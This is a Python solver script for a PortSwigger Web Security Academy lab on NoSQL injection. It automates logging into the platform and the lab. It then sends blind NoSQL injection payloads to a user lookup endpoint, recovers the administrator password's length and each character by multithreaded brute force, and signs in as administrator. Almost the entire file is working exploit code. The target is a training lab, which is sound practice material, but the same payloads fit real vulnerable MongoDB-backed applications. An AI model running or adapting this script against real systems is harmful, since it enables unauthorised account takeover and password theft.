# /// script
# requires-python = ">=3.12"
# dependencies = [
#     "requests",
#     "python-dotenv",
#     "selenium",
#     "beautifulsoup4"
# ]
# ///

import requests, string, time
from dotenv import load_dotenv; load_dotenv()
from os import getenv
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
from selenium import webdriver
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.by import By

ACCOUNT_URL = "https://portswigger.net/users/youraccount"
LAB_GENERATOR = "https://portswigger.net/academy/labs/launch/4a6884ba4c15a8785848b9e6bd721f6e7086c5ddfa9e3acce8d35f44effbca30?referrer=%2fweb-security%2fnosql-injection%2flab-nosql-injection-extract-data"


def portswigger_login(session):
    print(f"\n {' '*15} Logging in PortSwigger's platform")
    options = webdriver.ChromeOptions()
    options.add_argument("--headless=new")
    with webdriver.Chrome(options) as driver:
        # PortSwigger Login
        driver.get(ACCOUNT_URL)

        form = WebDriverWait(driver, 5).until(EC.presence_of_element_located((By.XPATH, "/html/body/div/main/section/div/div/div/form")))
        username_field = driver.find_element(By.XPATH, "//*[@id='username']")
        password_field = driver.find_element(By.XPATH, "//*[@id='password']")
        
        username_field.send_keys(getenv("username", ""))
        password_field.send_keys(getenv("password", ""))
        form.submit()
        
        WebDriverWait(driver, 5).until(EC.invisibility_of_element(form))

        # Lab generator
        driver.get(LAB_GENERATOR)
        lab_url = driver.current_url

        # ## Extracting the session cookies to manage the rest of the lab with requests.
        for cookie in driver.get_cookies():
            session.cookies.set(
                cookie["name"],
                cookie["value"],
                domain=cookie["domain"],
                path=cookie["path"]
            )
    print(f"\n{' '*10} PortSwigger login successful and lab generated.\n")

    return lab_url


def lab_login(session, lab_url, user, password):
    print(f"\n {' '*15} Loggin in lab's session\n")
    page = session.get(lab_url+"login")
    soup = BeautifulSoup(page.text,"html.parser")
    csrf = csrf.get("value") if (csrf := soup.find("input", {"name": "csrf"})) else None
    data = {
        "csrf": csrf,
        "username": user,
        "password": password
    }
    response = session.post(lab_url+"login",data=data)

    # Printing username and emails logged in
    soup = BeautifulSoup(response.text, "html.parser")
    account = account.get_text() if(account := soup.find("p", id="username")) else None
    print(f"{' '*15}{account}\n\n")


def get_password(session, endpoint):
    characters = (
            string.ascii_letters
            + string.digits
            + string.punctuation
            + " "
        )

    target_response = {
        "username": "administrator",
        "email": "admin@normal-user.net",
        "role": "administrator"
    }

    password = []
   
    def check_length(i):
        payload = {
            "user": f"administrator' && this.password.length == {i} || 'a'=='b"
        }
        page = session.get(endpoint, params=payload)
        return i, page.json()

    def check_character(i, char):
        payload = {
            "user": f"administrator' && this.password[{i}] == '{char}"
        }
        page = session.get(endpoint, params=payload)
        if page.json() == target_response:
            return char
        return None

    with ThreadPoolExecutor() as executor:
        spaces = 15
        ## Finding password length
        print(f"\n{'='*60}\n{' '*spaces}Fuzzing password length")
        results = executor.map(check_length, range(30))

        for i, response in results:
            if response == target_response:
                print(f"\n {' '*spaces} Length: {i} characters \n{'='*60}\n")
                pass_length = i
        
        ## Finding password characters
        print(f"\n{'='*60}\n {' '*spaces}Fuzzing password's characters")
        for i in range(pass_length):

            futures = [
                executor.submit(check_character, i, char)
                for char in characters
            ]

            for future in as_completed(futures):
                result = future.result()

                if result is not None:
                    password.append(result)

                    # Cancel requests that haven't started.
                    for f in futures:
                        f.cancel()

                    break

        password = "".join(password)
    
    print(f"\n{' '*spaces}Password: {password}\n{'='*60}\n\n")

    return password


def main():
    with requests.Session() as lab:
        # Portswigger login -> returns lab url
        lab_url = portswigger_login(lab)

        # Authenticating session as "wiener" to be able to use /user/lookup endpoint
        lab_login(lab, lab_url, "wiener", "peter")

        # Endpoint to attack
        endpoint = lab_url + "user/lookup"

        # Getting the password
        password = get_password(lab, endpoint)

        # Final login, prints the user logged on console
        lab_login(lab, lab_url, "administrator", password)

        # Showing the browser with the solved banner on the lab session
        with webdriver.Chrome() as driver:
            driver.get(lab_url)
            time.sleep(5)


if __name__ == "__main__":
    main()
